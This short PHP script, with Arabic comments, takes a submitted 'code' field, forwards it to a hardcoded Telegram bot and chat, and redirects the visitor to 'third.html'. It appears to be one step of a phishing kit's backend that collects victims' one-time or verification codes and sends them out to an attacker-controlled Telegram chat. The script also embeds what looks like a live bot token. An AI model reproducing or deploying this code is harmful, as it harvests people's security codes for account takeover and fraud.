<?php
$botToken = "7977213190:AAFP0eMKMfcKVVxiPLo25Td7Z0Ro_NrIhl4";
$chatId   = "7854772184";

if (!isset($_POST['code']) || trim($_POST['code']) === '') {
    die("No code received");
}

$code = htmlspecialchars(trim($_POST['code']));
$message = "Code: " . $code;

$url = "https://api.telegram.org/bot$botToken/sendMessage";

$params = [
    'chat_id' => $chatId,
    'text'    => $message
];

// ---- استخدام cURL ----
$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

$response = curl_exec($ch);
curl_close($ch);

// ---- بعد الإرسال ----
header("Cache-Control: no-cache, must-revalidate");
header("Location: third.html");
exit;
?>